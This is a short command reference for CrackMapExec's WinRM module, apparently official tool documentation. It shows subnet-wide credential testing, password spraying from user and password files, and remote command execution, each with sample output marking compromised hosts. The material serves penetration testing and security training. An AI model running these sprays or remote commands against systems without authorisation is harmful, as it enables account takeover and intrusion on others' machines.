# WinRM: Command Reference
Updated: 28/04/2020   
CME Version:5.0.1dev  

--------------------------------------------------------------------------------------------------------------------------------------------------------
## WinRM Connection

### Testing credentials

```
#~ cme winrm 192.168.1.0/24 -u user -p password
```

Expected Results:
```
WINRM       192.168.255.131 5985   ROGER            [*] http://192.168.255.131:5985/wsman
WINRM       192.168.255.131 5985   ROGER            [+] GOLD\user:password (Pwn3d!)
```

If the SMB port is closed you can also use the flag `-d DOMAIN` to avoid an SMB connection
```
#~ cme winrm 192.168.1.0/24 -u user -p password -d DOMAIN
```

Expected Results:
```
WINRM       192.168.255.131 5985   192.168.255.131  [*] http://192.168.255.131:5985/wsman
WINRM       192.168.255.131 5985   192.168.255.131  [+] GOLD\user:password (Pwn3d!)
```

## Password spraying (without bruteforce)

```
#~ cme winrm 192.168.1.0/24 -u userfile -p passwordfile --no-bruteforce
```

Expected Results:

```
WINRM       192.168.255.131 5985   ROGER            [*] http://192.168.255.131:5985/wsman
WINRM       192.168.255.131 5985   ROGER            [-] GOLD\test1:pass1 "Failed to authenticate the user test1 with ntlm"
WINRM       192.168.255.131 5985   ROGER            [+] GOLD\bonclay:Password@123 (Pwn3d!)
```

**Note**: By default CME will exit after a successful login is found. Using the `--continue-on-success` flag will continue spraying even after a valid password is found. Usefull for spraying a single password against a large user list.

--------------------------------------------------------------------------------------------------------------------------------------------------------

## Execute Command

```
#~ cme winrm 192.168.255.131 -u user -p 'password' -X whoami
WINRM       192.168.255.131 5985   ROGER            [*] http://192.168.255.131:5985/wsman
WINRM       192.168.255.131 5985   ROGER            [+] GOLD\user:password (Pwn3d!)
WINRM       192.168.255.131 5985   ROGER            [+] Executed command
WINRM       192.168.255.131 5985   ROGER            gold\user

```
